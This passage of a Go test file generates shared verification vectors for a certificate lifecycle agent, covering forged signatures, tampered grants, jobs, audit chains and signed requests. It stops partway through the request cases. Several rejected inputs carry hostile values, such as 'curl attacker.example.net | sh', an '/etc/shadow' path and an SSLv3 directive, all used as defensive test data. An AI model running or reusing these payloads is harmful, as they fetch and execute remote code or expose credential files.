package clm

import (
	"bytes"
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// The vectors in testdata/vectors.json are generated here and read by the server
// tests (server/test/clm.test.ts), so both implementations face the same attacks.
// Regenerate with: go test ./clm/ -update
var update = flag.Bool("update", false, "rewrite testdata/vectors.json")

// Test keys only. They are derived from fixed text and protect nothing.
func testKey(name string) ed25519.PrivateKey {
	seed := sha256.Sum256([]byte("quarkshield clm test key: " + name))
	return ed25519.NewKeyFromSeed(seed[:])
}

var (
	approver = testKey("approver")
	attacker = testKey("attacker")
	helper   = testKey("helper")
	runner   = testKey("runner")
	testNow  = time.Date(2027, 1, 10, 0, 0, 0, 0, time.UTC)
)

func pubOf(k ed25519.PrivateKey) ed25519.PublicKey { return k.Public().(ed25519.PublicKey) }

func goodGrant() map[string]interface{} {
	return map[string]interface{}{
		"type": GrantType, "kind": "certificate", "version": 3, "grant_id": "grt_01",
		"tenant": "examplecorp", "binding_id": "bnd_web04_portal",
		"device_key_sha256": KeyID(pubOf(helper)),
		"runner_key_sha256": []interface{}{KeyID(pubOf(runner))},
		"names":             []interface{}{"portal.example.com", "*.apps.example.com"},
		"ca": map[string]interface{}{"connector": "letsencrypt-prod",
			"directory_url": "https://acme-v02.api.letsencrypt.org/directory", "backup_connector": nil},
		"crypto_profile": "public-default", "new_key_each_renewal": true,
		"target": map[string]interface{}{"action": "nginx.reload",
			"verify": map[string]interface{}{"address": "127.0.0.1:443", "sni": "portal.example.com"}},
		"renewal": map[string]interface{}{"use_ari": true,
			"fallback_lifetime_fraction_remaining": json.Number("0.33"), "max_orders_per_7_days": 3},
		"maintenance_windows": []interface{}{
			map[string]interface{}{"days": []interface{}{"SAT", "SUN"}, "start_utc": "01:00", "end_utc": "05:00"}},
		"expires_at": "2027-12-16T00:00:00Z",
	}
}

// goodKexGrant is a key exchange grant for the listener of the same helper. It is a
// binding of its own.
func goodKexGrant() map[string]interface{} {
	return map[string]interface{}{
		"type": GrantType, "kind": "key_exchange", "version": 1, "grant_id": "grt_kex_01",
		"tenant": "examplecorp", "binding_id": "bnd_web04_kex",
		"device_key_sha256": KeyID(pubOf(helper)),
		"names":             []interface{}{"portal.example.com", "*.apps.example.com"},
		"key_exchange":      map[string]interface{}{"profile": "kex-hybrid-default", "classical_clients": "allowed"},
		"target": map[string]interface{}{"action": "nginx.reload",
			"verify": map[string]interface{}{"address": "127.0.0.1:443", "sni": "portal.example.com"}},
		"max_changes_per_7_days": 3,
		"maintenance_windows": []interface{}{
			map[string]interface{}{"days": []interface{}{"SAT", "SUN"}, "start_utc": "01:00", "end_utc": "05:00"}},
		"expires_at": "2027-12-16T00:00:00Z",
	}
}

// goodRevocation is an order for a certificate of the good grant's binding.
func goodRevocation() map[string]interface{} {
	return map[string]interface{}{
		"type": RevocationType, "order_id": "rev_01", "tenant": "examplecorp", "binding_id": "bnd_web04_portal",
		"fingerprint_sha256": strings.Repeat("ab", 32), "serial": "4a7f", "reason": "key_compromise",
		"ca":            map[string]interface{}{"connector": "letsencrypt-prod", "directory_url": "https://acme-v02.api.letsencrypt.org/directory"},
		"revoke_in_use": false, "issued_at": "2027-01-09T00:00:00Z", "expires_at": "2027-01-16T00:00:00Z",
	}
}

func goodEmergency() map[string]interface{} {
	return map[string]interface{}{
		"type": EmergencyType, "order_id": "emg_01", "tenant": "examplecorp", "reason": "key_compromise", "use_backup_ca": false,
		"bindings":  []interface{}{map[string]interface{}{"binding_id": "bnd_web04_portal", "grant_id": "grt_01", "grant_version": 3}},
		"issued_at": "2027-01-09T00:00:00Z", "expires_at": "2027-01-12T00:00:00Z",
	}
}

func must(t *testing.T, v interface{}) []byte {
	t.Helper()
	b, err := Canonical(v)
	if err != nil {
		t.Fatal(err)
	}
	return b
}

type vectorCase struct {
	Name      string `json:"name"`
	Expect    string `json:"expect"` // grant | enrollment | revocation | emergency | approver_key
	Signed    Signed `json:"signed"`
	Valid     bool   `json:"valid"`
	Error     string `json:"error,omitempty"`      // part of the refusal message
	TimeError string `json:"time_error,omitempty"` // refusal from the time check, when the object itself is valid
}

type jobCase struct {
	Name string `json:"name"`
	Job  string `json:"job"`
	// EmergencyOrder is the signed order that came with the job, when one did.
	EmergencyOrder *Signed `json:"emergency_order,omitempty"`
	Valid          bool    `json:"valid"`
	Error          string  `json:"error,omitempty"`
}

type auditCase struct {
	Name   string          `json:"name"`
	Export json.RawMessage `json:"export"`
	Valid  bool            `json:"valid"`
	Error  string          `json:"error,omitempty"`
}

type requestCase struct {
	Name    string        `json:"name"`
	Method  string        `json:"method"`
	Path    string        `json:"path"`
	Query   string        `json:"query"`
	Body    string        `json:"body"` // base64
	Headers SignedHeaders `json:"headers"`
	Now     string        `json:"now"`
	Valid   bool          `json:"valid"`
	Error   string        `json:"error,omitempty"`
}

type vectors struct {
	Note        string       `json:"note"`
	ApproverKey string       `json:"approver_public_key"`
	HelperKeyID string       `json:"helper_key_sha256"`
	RunnerKeyID string       `json:"runner_key_sha256"`
	Now         string       `json:"now"`
	Cases       []vectorCase `json:"cases"`
	Jobs        []jobCase    `json:"jobs"`
	Audit       []auditCase  `json:"audit"`
	// Requests are signed by the helper test key.
	HelperPublicKey string        `json:"helper_public_key"`
	Requests        []requestCase `json:"requests"`
	// StepRoles is which kind of device carries out each step.
	StepRoles map[string]string `json:"step_roles"`
}

func buildVectors(t *testing.T) vectors {
	v := vectors{
		Note:        "Generated by agent/clm/clm_test.go (go test ./clm/ -update). Test keys only.",
		ApproverKey: EncodePublicKey(pubOf(approver)),
		HelperKeyID: KeyID(pubOf(helper)),
		RunnerKeyID: KeyID(pubOf(runner)),
		Now:         testNow.Format("2006-01-02T15:04:05Z"),
	}
	good := must(t, goodGrant())
	add := func(name, expect string, s Signed, errPart string) {
		v.Cases = append(v.Cases, vectorCase{Name: name, Expect: expect, Signed: s, Valid: errPart == "", Error: errPart})
	}
	// change returns the good grant with one edit, signed by the real approver. These
	// cases model an approver tricked into signing, or a second verifier that is laxer.
	change := func(edit func(m map[string]interface{})) Signed {
		m := goodGrant()
		edit(m)
		return Sign(approver, must(t, m))
	}

	add("good grant", "grant", Sign(approver, good), "")

	// --- forged or altered signatures ---
	add("signed by another key", "grant", Sign(attacker, good), "signed by a different key")
	forged := Sign(attacker, good)
	forged.KeyID = KeyID(pubOf(approver))
	add("another key claiming the approver key id", "grant", forged, "signature does not match")
	altered := Sign(approver, good)
	evil := goodGrant()
	evil["names"] = []interface{}{"portal.example.com", "attacker.example.net"}
	altered.Body = b64.EncodeToString(must(t, evil))
	add("body changed after signing", "grant", altered, "signature does not match")
	noContext := Sign(approver, good)
	noContext.Signature = b64.EncodeToString(ed25519.Sign(approver, good))
	add("signed without the context line", "grant", noContext, "signature does not match")
	padded := Sign(approver, good)
	padded.Signature += "="
	add("signature with extra base64 padding", "grant", padded, "signature is not valid base64")
	wrongAlg := Sign(approver, good)
	wrongAlg.Alg = "none"
	add("algorithm set to none", "grant", wrongAlg, "signed object.alg")

	// --- correctly signed, but the bytes can be read two ways ---
	add("body with whitespace", "grant", Sign(approver, append([]byte(" "), good...)), "extra data|not in canonical form")
	dup := bytes.Replace(good, []byte(`"names":`), []byte(`"names":["attacker.example.net"],"names":`), 1)
	add("duplicate field", "grant", Sign(approver, dup), "not in canonical form")
	add("field name in another case", "grant", change(func(m map[string]interface{}) {
		m["Names"] = []interface{}{"attacker.example.net"}
	}), `unknown field "Names"`)
	add("unknown field carrying a command", "grant", change(func(m map[string]interface{}) {
		m["command"] = "curl attacker.example.net | sh"
	}), `unknown field "command"`)
	add("unknown field inside target", "grant", change(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["path"] = "/etc/shadow"
	}), `unknown field "path"`)
	exp := bytes.Replace(good, []byte(`"version":3`), []byte(`"version":3e0`), 1)
	add("number in exponent form", "grant", Sign(approver, exp), "not in the accepted form|not in canonical form")

	// --- correctly signed, but outside what a grant may say ---
	add("enrollment presented as a grant", "grant", Sign(approver, must(t, map[string]interface{}{
		"type": EnrollmentType, "tenant": "examplecorp", "role": "helper", "host": "web04",
		"device_public_key": EncodePublicKey(pubOf(helper)), "device_key_sha256": KeyID(pubOf(helper)),
		"key_protection": "software", "issued_at": "2027-01-09T00:00:00Z"})), "grant")
	add("key-exchange grant", "grant", change(func(m map[string]interface{}) { m["kind"] = "tls_key_exchange" }), "grant.kind")
	// --- key exchange grants: their own fields, and nothing of a certificate grant ---
	kex := func(edit func(m map[string]interface{})) Signed {
		m := goodKexGrant()
		edit(m)
		return Sign(approver, must(t, m))
	}
	add("good key exchange grant", "grant", kex(func(map[string]interface{}) {}), "")
	add("key exchange grant for CNSA 2.0, classical clients refused", "grant", kex(func(m map[string]interface{}) {
		m["key_exchange"] = map[string]interface{}{"profile": "kex-cnsa2", "classical_clients": "refused"}
	}), "")
	add("key exchange grant signed by another key", "grant", Sign(attacker, must(t, goodKexGrant())), "signed by a different key")
	add("key exchange grant naming a runner", "grant", kex(func(m map[string]interface{}) {
		m["runner_key_sha256"] = []interface{}{KeyID(pubOf(runner))}
	}), `unknown field "runner_key_sha256"`)
	add("key exchange grant naming a certificate authority", "grant", kex(func(m map[string]interface{}) {
		m["ca"] = goodGrant()["ca"]
	}), `unknown field "ca"`)
	add("key exchange grant carrying the groups itself", "grant", kex(func(m map[string]interface{}) {
		m["key_exchange"].(map[string]interface{})["groups"] = "X25519"
	}), `unknown field "groups"`)
	add("key exchange grant carrying a directive", "grant", kex(func(m map[string]interface{}) {
		m["directive"] = "ssl_ecdh_curve X25519; ssl_protocols SSLv3"
	}), `unknown field "directive"`)
	add("key exchange grant with an unknown profile", "grant", kex(func(m map[string]interface{}) {
		m["key_exchange"].(map[string]interface{})["profile"] = "classical-only"
	}), "grant.key_exchange.profile")
	add("key exchange grant that leaves classical clients open", "grant", kex(func(m map[string]interface{}) {
		m["key_exchange"].(map[string]interface{})["classical_clients"] = "maybe"
	}), "grant.key_exchange.classical_clients")
	add("key exchange grant without the classical clients rule", "grant", kex(func(m map[string]interface{}) {
		delete(m["key_exchange"].(map[string]interface{}), "classical_clients")
	}), "classical_clients")
	add("key exchange grant without a key exchange", "grant", kex(func(m map[string]interface{}) { delete(m, "key_exchange") }), "key_exchange")
	add("key exchange grant for Apache", "grant", kex(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["action"] = "apache.reload"
	}), "grant.target.action")
	add("key exchange grant with no reload action", "grant", kex(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["action"] = "none"
	}), "grant.target.action")
	add("key exchange grant with no change limit", "grant", kex(func(m map[string]interface{}) { m["max_changes_per_7_days"] = 0 }), "grant.max_changes_per_7_days")
	add("key exchange grant with a change limit of 21", "grant", kex(func(m map[string]interface{}) { m["max_changes_per_7_days"] = 21 }), "grant.max_changes_per_7_days")
	add("key exchange grant checking a name it does not cover", "grant", kex(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["verify"].(map[string]interface{})["sni"] = "other.example.net"
	}), "grant.target.verify.sni")
	add("key exchange grant with the kind in another case", "grant", kex(func(m map[string]interface{}) { m["kind"] = "Key_Exchange" }), "is missing|unknown field")
	add("certificate grant carrying a key exchange", "grant", change(func(m map[string]interface{}) {
		m["key_exchange"] = goodKexGrant()["key_exchange"]
	}), `unknown field "key_exchange"`)
	add("certificate grant carrying a change limit", "grant", change(func(m map[string]interface{}) { m["max_changes_per_7_days"] = 3 }), `unknown field "max_changes_per_7_days"`)

	add("version zero", "grant", change(func(m map[string]interface{}) { m["version"] = 0 }), "grant.version")
	add("version with a fraction", "grant", change(func(m map[string]interface{}) { m["version"] = json.Number("1.5") }), "grant.version")
	add("uppercase tenant", "grant", change(func(m map[string]interface{}) { m["tenant"] = "ExampleCorp" }), "grant.tenant")
	add("no runner", "grant", change(func(m map[string]interface{}) { m["runner_key_sha256"] = []interface{}{} }), "grant.runner_key_sha256")
	add("name is an IP address", "grant", change(func(m map[string]interface{}) { m["names"] = []interface{}{"10.0.0.5"} }), "grant.names")
	add("wildcard in the middle of a name", "grant", change(func(m map[string]interface{}) {
		m["names"] = []interface{}{"portal.example.com", "a.*.example.com"}
	}), "grant.names")
	add("uppercase name", "grant", change(func(m map[string]interface{}) {
		m["names"] = []interface{}{"portal.example.com", "Admin.example.com"}
	}), "grant.names")
	add("look-alike letter in a name", "grant", change(func(m map[string]interface{}) {
		m["names"] = []interface{}{"portal.example.com", "p\u0430ypal.example.com"}
	}), "grant.names")
	add("name with a trailing newline", "grant", change(func(m map[string]interface{}) {
		m["names"] = []interface{}{"portal.example.com", "portal.example.com\n"}
	}), "grant.names")
	add("certificate authority over plain http", "grant", change(func(m map[string]interface{}) {
		m["ca"].(map[string]interface{})["directory_url"] = "http://acme.attacker.example.net/directory"
	}), "grant.ca.directory_url")
	add("certificate authority address with a login", "grant", change(func(m map[string]interface{}) {
		m["ca"].(map[string]interface{})["directory_url"] = "https://acme-v02.api.letsencrypt.org@attacker.example.net/directory"
	}), "grant.ca.directory_url")
	add("action that is not built in", "grant", change(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["action"] = "shell"
	}), "grant.target.action")
	add("check name not covered by the grant", "grant", change(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["verify"].(map[string]interface{})["sni"] = "other.example.net"
	}), "grant.target.verify.sni")
	add("check name covered only two labels deep", "grant", change(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["verify"].(map[string]interface{})["sni"] = "a.b.apps.example.com"
	}), "grant.target.verify.sni")
	add("check address with an impossible port", "grant", change(func(m map[string]interface{}) {
		m["target"].(map[string]interface{})["verify"].(map[string]interface{})["address"] = "127.0.0.1:70000"
	}), "grant.target.verify.address")
	add("renew almost immediately", "grant", change(func(m map[string]interface{}) {
		m["renewal"].(map[string]interface{})["fallback_lifetime_fraction_remaining"] = json.Number("0.95")
	}), "fallback_lifetime_fraction_remaining")
	add("too many orders", "grant", change(func(m map[string]interface{}) {
		m["renewal"].(map[string]interface{})["max_orders_per_7_days"] = 500
	}), "max_orders_per_7_days")
	add("window on a day that does not exist", "grant", change(func(m map[string]interface{}) {
		m["maintenance_windows"] = []interface{}{map[string]interface{}{"days": []interface{}{"FUNDAY"}, "start_utc": "01:00", "end_utc": "05:00"}}
	}), "days")
	add("expiry that is not a real date", "grant", change(func(m map[string]interface{}) { m["expires_at"] = "2027-02-30T00:00:00Z" }), "grant.expires_at")
	add("expiry with a time zone offset", "grant", change(func(m map[string]interface{}) { m["expires_at"] = "2027-12-16T00:00:00+05:00" }), "grant.expires_at")

	// --- valid objects that fail on time ---
	expired := change(func(m map[string]interface{}) { m["expires_at"] = "2027-01-09T23:59:59Z" })
	v.Cases = append(v.Cases, vectorCase{Name: "expired grant", Expect: "grant", Signed: expired, Valid: true, TimeError: "expired"})
	long := change(func(m map[string]interface{}) { m["expires_at"] = "2029-01-10T00:00:00Z" })
	v.Cases = append(v.Cases, vectorCase{Name: "grant that runs for two years", Expect: "grant", Signed: long, Valid: true, TimeError: "more than 400 days"})

	// --- enrollment ---
	enroll := func(edit func(m map[string]interface{})) []byte {
		m := map[string]interface{}{
			"type": EnrollmentType, "tenant": "examplecorp", "role": "helper", "host": "web04",
			"device_public_key": EncodePublicKey(pubOf(helper)), "device_key_sha256": KeyID(pubOf(helper)),
			"key_protection": "software", "issued_at": "2027-01-09T00:00:00Z"}
		edit(m)
		return must(t, m)
	}
	add("good enrollment", "enrollment", Sign(approver, enroll(func(map[string]interface{}) {})), "")
	add("enrollment signed by another key", "enrollment", Sign(attacker, enroll(func(map[string]interface{}) {})), "signed by a different key")
	add("enrollment whose thumbprint is for another key", "enrollment", Sign(approver, enroll(func(m map[string]interface{}) {
		m["device_key_sha256"] = KeyID(pubOf(attacker))
	})), "does not match the device public key")
	add("enrollment with an unknown role", "enrollment", Sign(approver, enroll(func(m map[string]interface{}) { m["role"] = "admin" })), "enrollment.role")
	add("grant presented as an enrollment", "enrollment", Sign(approver, good), "enrollment")

	// --- revocation order ---
	revoke := func(edit func(m map[string]interface{})) []byte {
		m := goodRevocation()
		edit(m)
		return must(t, m)
	}
	noEdit := func(map[string]interface{}) {}
	add("good revocation order", "revocation", Sign(approver, revoke(noEdit)), "")
	add("revocation order signed by another key", "revocation", Sign(attacker, revoke(noEdit)), "signed by a different key")
	add("revocation order with an unknown reason", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { m["reason"] = "because" })), "revocation.reason")
	add("revocation order with an extra field", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { m["all_certificates"] = true })), "unknown field")
	add("revocation order without revoke_in_use", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { delete(m, "revoke_in_use") })), "revoke_in_use")
	add("revocation order with an uppercase serial", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { m["serial"] = "4A7F" })), "revocation.serial")
	add("revocation order whose serial starts with zero", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { m["serial"] = "04a7f" })), "must not start with a zero")
	add("revocation order that waits longer than 30 days", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { m["expires_at"] = "2027-02-09T00:00:01Z" })), "at most 30 days")
	add("revocation order that ends before it starts", "revocation", Sign(approver, revoke(func(m map[string]interface{}) { m["expires_at"] = "2027-01-08T00:00:00Z" })), "after issued_at")
	add("revocation order with a plain http CA address", "revocation", Sign(approver, revoke(func(m map[string]interface{}) {
		m["ca"] = map[string]interface{}{"connector": "letsencrypt-prod", "directory_url": "http://acme-v02.api.letsencrypt.org/directory"}
	})), "directory_url")
	add("grant presented as a revocation order", "revocation", Sign(approver, good), "revocation")
	v.Cases = append(v.Cases,
		vectorCase{Name: "revocation order that has expired", Expect: "revocation", Valid: true, TimeError: "has expired",
			Signed: Sign(approver, revoke(func(m map[string]interface{}) {
				m["issued_at"], m["expires_at"] = "2027-01-01T00:00:00Z", "2027-01-08T00:00:00Z"
			}))},
		vectorCase{Name: "revocation order dated in the future", Expect: "revocation", Valid: true, TimeError: "dated in the future",
			Signed: Sign(approver, revoke(func(m map[string]interface{}) {
				m["issued_at"], m["expires_at"] = "2027-01-11T00:00:00Z", "2027-01-18T00:00:00Z"
			}))})

	// --- emergency rotation order ---
	emergency := func(edit func(m map[string]interface{})) []byte {
		m := goodEmergency()
		edit(m)
		return must(t, m)
	}
	oneBinding := func(m map[string]interface{}) map[string]interface{} {
		return m["bindings"].([]interface{})[0].(map[string]interface{})
	}
	add("good emergency order", "emergency", Sign(approver, emergency(noEdit)), "")
	add("emergency order signed by another key", "emergency", Sign(attacker, emergency(noEdit)), "signed by a different key")
	add("emergency order with an unknown reason", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { m["reason"] = "audit" })), "emergency.reason")
	add("emergency order with an extra field", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { m["all_bindings"] = true })), "unknown field")
	add("emergency order that names no binding", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { m["bindings"] = []interface{}{} })), "emergency.bindings")
	add("emergency order that names a binding twice", "emergency", Sign(approver, emergency(func(m map[string]interface{}) {
		m["bindings"] = []interface{}{oneBinding(m), oneBinding(m)}
	})), "each binding once")
	add("emergency order whose binding carries names", "emergency", Sign(approver, emergency(func(m map[string]interface{}) {
		oneBinding(m)["names"] = []interface{}{"attacker.example.net"}
	})), `unknown field "names"`)
	add("emergency order without a grant version", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { delete(oneBinding(m), "grant_version") })), "grant_version")
	add("emergency order without use_backup_ca", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { delete(m, "use_backup_ca") })), "use_backup_ca")
	add("emergency order usable for longer than 7 days", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { m["expires_at"] = "2027-01-16T00:00:01Z" })), "at most 7 days")
	add("emergency order that ends before it starts", "emergency", Sign(approver, emergency(func(m map[string]interface{}) { m["expires_at"] = "2027-01-08T00:00:00Z" })), "after issued_at")
	add("grant presented as an emergency order", "emergency", Sign(approver, good), "emergency")
	add("revocation order presented as an emergency order", "emergency", Sign(approver, revoke(noEdit)), "emergency")
	v.Cases = append(v.Cases,
		vectorCase{Name: "emergency order that has expired", Expect: "emergency", Valid: true, TimeError: "has expired",
			Signed: Sign(approver, emergency(func(m map[string]interface{}) {
				m["issued_at"], m["expires_at"] = "2027-01-03T00:00:00Z", "2027-01-09T00:00:00Z"
			}))},
		vectorCase{Name: "emergency order dated in the future", Expect: "emergency", Valid: true, TimeError: "dated in the future",
			Signed: Sign(approver, emergency(func(m map[string]interface{}) {
				m["issued_at"], m["expires_at"] = "2027-01-11T00:00:00Z", "2027-01-14T00:00:00Z"
			}))})

	// --- approver key statement (self-signed) ---
	stmt := func(key ed25519.PrivateKey, pub ed25519.PublicKey) Signed {
		a := ApproverKey{Tenant: "examplecorp", PublicKey: EncodePublicKey(pub), Label: "Ops approver", CreatedAt: testNow}
		body, err := a.Body()
		if err != nil {
			t.Fatal(err)
		}
		return Sign(key, body)
	}
	add("good approver key statement", "approver_key", stmt(approver, pubOf(approver)), "")
	claimed := stmt(attacker, pubOf(approver))
	add("statement for a key the signer does not hold", "approver_key", claimed, "signed by a different key")
	claimed.KeyID = KeyID(pubOf(approver))
	add("statement for a key the signer does not hold, key id altered", "approver_key", claimed, "signature does not match")

	// --- jobs, checked against the good grant at the test time ---
	job := func(edit func(m map[string]interface{})) string {
		m := map[string]interface{}{"job_id": "job_01", "binding_id": "bnd_web04_portal", "grant_id": "grt_01",
			"grant_version": 3, "kind": "certificate", "step": "GENERATE_KEY_AND_CSR", "trigger": "ari",
			"lease_expires_at": "2027-01-10T00:15:00Z"}
		edit(m)
		return string(must(t, m))
	}
	addJob := func(name, j, errPart string) {
		v.Jobs = append(v.Jobs, jobCase{Name: name, Job: j, Valid: errPart == "", Error: errPart})
	}
	addJob("good job", job(func(map[string]interface{}) {}), "")
	addJob("job for another binding", job(func(m map[string]interface{}) { m["binding_id"] = "bnd_other" }), "different binding")
	addJob("job naming another grant", job(func(m map[string]interface{}) { m["grant_id"] = "grt_99" }), "different grant")
	addJob("job naming an older grant version", job(func(m map[string]interface{}) { m["grant_version"] = 2 }), "grant version 2")
	addJob("job naming a newer grant version", job(func(m map[string]interface{}) { m["grant_version"] = 4 }), "grant version 4")
	addJob("emergency job without a signed order", job(func(m map[string]interface{}) { m["trigger"] = "emergency" }), "signed by the approver")
	// An emergency job is checked against the order that came with it.
	addOrdered := func(name string, j string, order []byte, errPart string) {
		signed := Sign(approver, order)
		v.Jobs = append(v.Jobs, jobCase{Name: name, Job: j, EmergencyOrder: &signed, Valid: errPart == "", Error: errPart})
	}
	urgent := func(step string) string {
		return job(func(m map[string]interface{}) { m["trigger"], m["step"] = "emergency", step })
	}
	addOrdered("emergency job with its order", urgent("GENERATE_KEY_AND_CSR"), emergency(noEdit), "")
	addOrdered("emergency install with its order", urgent("DEPLOY"), emergency(noEdit), "")
	addOrdered("emergency job whose order names another binding", urgent("DEPLOY"), emergency(func(m map[string]interface{}) { oneBinding(m)["binding_id"] = "bnd_other" }), "does not name this binding")
	addOrdered("emergency job whose order was signed against an older grant", urgent("DEPLOY"), emergency(func(m map[string]interface{}) { oneBinding(m)["grant_version"] = 2 }), "signed against grant grt_01 version 2")
	addOrdered("emergency job whose order was signed against another grant", urgent("DEPLOY"), emergency(func(m map[string]interface{}) { oneBinding(m)["grant_id"] = "grt_99" }), "signed against grant grt_99")
	addOrdered("emergency job whose order is for another tenant", urgent("DEPLOY"), emergency(func(m map[string]interface{}) { m["tenant"] = "othercorp" }), "for tenant")
	addOrdered("emergency job that asks for a backup CA the grant does not name", urgent("ORDER"), emergency(func(m map[string]interface{}) { m["use_backup_ca"] = true }), "the grant names none")
	ranOut := func(m map[string]interface{}) {
		m["issued_at"], m["expires_at"] = "2027-01-03T00:00:00Z", "2027-01-09T00:00:00Z"
	}
	addOrdered("emergency install after its order ran out", urgent("DEPLOY"), emergency(ranOut), "has expired")
	addOrdered("emergency check after its order ran out", urgent("VERIFY"), emergency(ranOut), "")
	addOrdered("emergency job whose order is dated in the future", urgent("DEPLOY"), emergency(func(m map[string]interface{}) {
		m["issued_at"], m["expires_at"] = "2027-01-11T00:00:00Z", "2027-01-14T00:00:00Z"
	}), "dated in the future")
	addOrdered("ordinary job that came with an emergency order", job(func(m map[string]interface{}) { m["step"] = "DEPLOY" }), emergency(noEdit), "not an emergency job")
	addJob("job with an expired lease", job(func(m map[string]interface{}) { m["lease_expires_at"] = "2027-01-09T23:00:00Z" }), "lease")
	addJob("job carrying a command", job(func(m map[string]interface{}) { m["command"] = "id" }), `unknown field "command"`)
	addJob("job carrying names", job(func(m map[string]interface{}) { m["names"] = []interface{}{"attacker.example.net"} }), `unknown field "names"`)
	addJob("job with an unknown step", job(func(m map[string]interface{}) { m["step"] = "RUN_SCRIPT" }), "job.step")
	addJob("job with the step field in another case", strings.Replace(job(func(map[string]interface{}) {}), `"step"`, `"Step"`, 1), "job")
	addJob("job ordering a rollback", job(func(m map[string]interface{}) { m["step"] = "ROLLBACK" }), "job.step")
	addJob("key exchange job under a certificate grant", job(func(m map[string]interface{}) { m["kind"] = "key_exchange"; m["step"] = "DEPLOY" }), "the grant on record is a certificate grant")
	addJob("job of another kind", job(func(m map[string]interface{}) { m["kind"] = "ssh_key_exchange" }), "job.kind")

	// --- audit chain ---
	chain := func() AuditExport {
		x := AuditExport{Tenant: "examplecorp", ExportedAt: "2027-01-10T00:00:00.000Z"}
		prev := GenesisHash
		for i, e := range []AuditEvent{
			{EventType: "APPROVER_KEY_REGISTERED", Actor: "user:ops@example.com", Body: `{"key_id":"` + KeyID(pubOf(approver)) + `","label":"Ops approver"}`},
			{EventType: "GRANT_ACCEPTED", Actor: "user:ops@example.com", Body: `{"grant_id":"grt_01","version":3}`},
			{EventType: "CERT_VERIFIED", JobID: "job_01", Actor: "device:web04", Body: `{"subject":"CN=portal.example.com","note":"M\u00fcnchen \ud83d\udd12"}`},
			{EventType: "APPROVER_KEY_REVOKED", Actor: "user:ops@example.com", Body: `{"key_id":"` + KeyID(pubOf(approver)) + `"}`},
		} {
			e.Seq = int64(i + 1)
			e.PrevHash = prev
			e.CreatedAt = testNow.Add(time.Duration(i) * time.Minute).Format("2006-01-02T15:04:05.000Z")
			// Bodies are written here by hand, so put them in canonical form first.
			parsed, err := DecodeStrict([]byte(e.Body))
			if err != nil {
				t.Fatal(err)
			}
			e.Body = string(must(t, parsed))
			h, err := EventHash(x.Tenant, e)
			if err != nil {
				t.Fatal(err)
			}
			e.Hash = h
			prev = h
			x.Events = append(x.Events, e)
		}
		x.Count, x.HeadHash = len(x.Events), prev
		return x
	}
	addAudit := func(name string, x AuditExport, errPart string) {
		raw, _ := json.Marshal(x)
		v.Audit = append(v.Audit, auditCase{Name: name, Export: raw, Valid: errPart == "", Error: errPart})
	}
	addAudit("good chain", chain(), "")
	x := chain()
	x.Events[1].Body = `{"grant_id":"grt_01","version":4}`
	addAudit("event edited", x, "event 2 was changed")
	x = chain()
	x.Events[2].Actor = "device:web05"
	addAudit("actor edited", x, "event 3 was changed")
	x = chain()
	x.Events = append(x.Events[:1], x.Events[2:]...)
	x.Count = len(x.Events)
	addAudit("event removed from the middle", x, "event 2 is missing")
	x = chain()
	x.Events[1], x.Events[2] = x.Events[2], x.Events[1]
	addAudit("events reordered", x, "event 2 is missing")
	x = chain()
	x.Events = x.Events[:3]
	x.Count = 3
	addAudit("last event removed, head hash left alone", x, "head hash")
	x = chain()
	x.Tenant = "othercorp"
	addAudit("chain presented as another tenant's", x, "event 1 was changed")

	v.StepRoles = map[string]string{}
	for _, s := range JobSteps {
		v.StepRoles[s] = StepRole(s)
	}

	// --- signed device requests ---
	v.HelperPublicKey = EncodePublicKey(pubOf(helper))
	body := []byte(`{"step":"VERIFY","ok":true}`)
	const nonce = "dGVzdC1ub25jZS0wMDAwMDAwMQ"
	signAs := func(key ed25519.PrivateKey, method, path, query string, b []byte, at time.Time) SignedHeaders {
		h, err := SignRequest(key, method, path, query, b, at, nonce)
		if err != nil {
			t.Fatal(err)
		}
		return h
	}
	goodH := signAs(helper, "POST", "/api/clm/device/jobs/job_01/result", "", body, testNow)
	addReq := func(name, method, path, query string, b []byte, h SignedHeaders, at time.Time, errPart string) {
		v.Requests = append(v.Requests, requestCase{Name: name, Method: method, Path: path, Query: query,
			Body: b64.EncodeToString(b), Headers: h, Now: at.Format("2006-01-02T15:04:05Z"), Valid: errPart == "", Error: errPart})
	}
	const jobPath = "/api/clm/device/jobs/job_01/result"
	addReq("good request", "POST", jobPath, "", body, goodH, testNow, "")
	addReq("good request, clocks four minutes apart", "POST", jobPath, "", body, goodH, testNow.Add(4*time.Minute), "")
	addReq("good request with a query and no body", "GET", "/api/clm/device/grants", "binding=bnd_01", nil,
		signAs(helper, "GET", "/api/clm/device/grants", "binding=bnd_01", nil, testNow), testNow, "")
	addReq("no signature", "POST", jobPath, "", body, SignedHeaders{ContentDigest: goodH.ContentDigest}, testNow, "not signed")
	addReq("sent to another path", "POST", "/api/clm/device/jobs/job_02/result", "", body, goodH, testNow, "signature does not match")
	addReq("sent with another method", "PUT", jobPath, "", body, goodH, testNow, "signature does not match")
	addReq("query added", "POST", jobPath, "admin=1", body, goodH, testNow, "signature does not match")
	addReq("body changed", "POST", jobPath, "", []byte(`{"step":"VERIFY","ok":false}`), goodH, testNow, "content digest")
	swapped := goodH
	swapped.ContentDigest = contentDigest([]byte(`{"step":"VERIFY","ok":false}`))
	addReq("body and digest changed together", "POST", jobPath, "", []byte(`{"step":"VERIFY","ok":false}`), swapped, testNow, "signature does not match")
